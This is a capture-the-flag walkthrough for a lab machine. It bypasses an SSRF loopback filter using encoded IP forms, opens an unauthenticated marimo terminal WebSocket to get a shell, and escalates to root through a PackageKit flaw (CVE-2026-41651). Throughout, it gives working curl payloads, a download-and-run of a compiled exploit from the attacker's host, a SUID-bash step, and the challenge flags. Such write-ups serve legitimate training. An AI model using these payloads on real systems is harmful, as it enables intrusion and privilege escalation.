
Target: 10.129.244.174
OS: Ubuntu Linux
Attack path: SSRF → marimo terminal WebSocket → PackageKit local privilege escalation

## 1. Port scan

I scanned all TCP ports and found SSH and the web server:

22/tcp  open  ssh
80/tcp  open  http
443/tcp open  ssl/http

Both HTTP ports redirected to https://cohort.htb/, and the TLS certificate covered cohort.htb and *.cohort.htb. I added the main hostname to /etc/hosts:

echo '10.129.244.174 cohort.htb' | sudo tee -a /etc/hosts

The site was a JavaScript-rendered Cohort Analytics page. Inspecting its frontend revealed a “Client Insights” form that submitted a source URL to POST /api/validate. The form’s URL validation made this endpoint a promising SSRF candidate.

## 2. Bypass the loopback check

The validator rejected the usual loopback spellings:

curl -sk -X POST https://cohort.htb/api/validate \
  -H 'Content-Type: application/json' \
  -d '{"url":"http://127.0.0.1/","format":"json"}'

curl -sk -X POST https://cohort.htb/api/validate \
  -H 'Content-Type: application/json' \
  -d '{"url":"http://localhost/","format":"json"}'

Both returned:

{"ok":false,"message":"Internal or loopback addresses are not permitted."}

The check matched literal host strings and did not normalize alternate representations of loopback. For example, the validator accepted the decimal form of 127.0.0.1:

curl -sk -X POST https://cohort.htb/api/validate \
  -H 'Content-Type: application/json' \
  -d '{"url":"http://2130706433/","format":"json"}'

Other forms I confirmed worked included 127.1 and 0177.0.0.1.

## 3. Find the hidden notebook hostname

The public /status endpoint was blocked when requested directly. The validator could fetch it from the server, though:

curl -sk -X POST https://cohort.htb/api/validate \
  -H 'Content-Type: application/json' \
  -d '{"url":"https://cohort.htb/status","format":"json"}'

The response preview disclosed the nginx upstreams, including the hidden notebook host:

{
  "service": "cohort-edge",
  "status": "ok",
  "generated_by": "nginx",
  "upstreams": [
    {"name":"marketing","host":"cohort.htb","root":"/var/www/cohort"},
    {"name":"insights-api","host":"cohort.htb","path":"/api/","target":"127.0.0.1:5000"},
    {
      "name":"notebooks",
      "host":"nb-1be3782a8afd3ad5.cohort.htb",
      "target":"127.0.0.1:8888",
      "note":"internal analyst workspace, not for external use"
    }
  ]
}

The internal service on port 8888 was marimo. Its version endpoint returned 0.20.4:

curl -sk -X POST https://cohort.htb/api/validate \
  -H 'Content-Type: application/json' \
  -d '{"url":"http://2130706433:8888/api/version","format":"json"}'

I added the discovered hostname locally:

echo '10.129.244.174 nb-1be3782a8afd3ad5.cohort.htb' | sudo tee -a /etc/hosts

## 4. Get a shell as marimo

The notebook’s normal web interface redirected to a login page. Its terminal WebSocket endpoint, however, did not require authentication. I connected with websocat:

websocat -k wss://nb-1be3782a8afd3ad5.cohort.htb/terminal/ws

At the resulting shell prompt, I ran:

id
cat /home/marimo/user.txt

The shell was running as marimo. The user flag was:

2a0bcae4ec9b1396d7fb6751b54e695f

## 5. Check for a local privilege escalation

I checked the installed PackageKit packages:

dpkg -l packagekit libpackagekit-glib2-18

The output showed PackageKit held at 1.2.8-2ubuntu1.2 while its supporting library was newer:

libpackagekit-glib2-18  1.2.8-2ubuntu1.5
packagekit              1.2.8-2ubuntu1.2

That PackageKit build is vulnerable to CVE-2026-41651, a local privilege escalation involving PackageKit transaction flags. The exploit creates a SUID-root Bash binary at /tmp/.suid_bash.

## 6. Compile and transfer the exploit

On my attacker machine, I fetched and compiled the C proof of concept. The source is available in the Pack2TheRoot lab repository (https://github.com/dinosn/pack2theroot-lab/blob/main/exploit/src/cve-2026-41651.c).

sudo apt-get install -y gcc pkg-config libglib2.0-dev

curl -fsSL \
  https://raw.githubusercontent.com/dinosn/pack2theroot-lab/main/exploit/src/cve-2026-41651.c \
  -o cve-2026-41651.c

gcc cve-2026-41651.c -o pk-exploit \
  $(pkg-config --cflags --libs glib-2.0 gio-2.0)

I served the binary on my HTB VPN interface. Replace the address below with your own VPN address if it differs:

python3 -m http.server 8765 --bind 10.10.14.74

From the marimo shell, I downloaded and ran it:

curl -fsS http://10.10.14.74:8765/pk-exploit -o /tmp/pk-exploit
chmod +x /tmp/pk-exploit
/tmp/pk-exploit

The exploit reported a PackageKit authentication error during execution, but continued polling and created /tmp/.suid_bash. I verified the file had the SUID bit set and was owned by root:

ls -l /tmp/.suid_bash

## 7. Read the root flag

I used the SUID Bash binary with -p to preserve its effective root privileges:

/tmp/.suid_bash -p -c 'cat /root/root.txt; id'

The root flag was:

551a4a755a8968d1f468efa387a7af22

## Flags

| Flag | Value |
|---|---|
| User | 2a0bcae4ec9b1396d7fb6751b54e695f |
| Root | 551a4a755a8968d1f468efa387a7af22 |
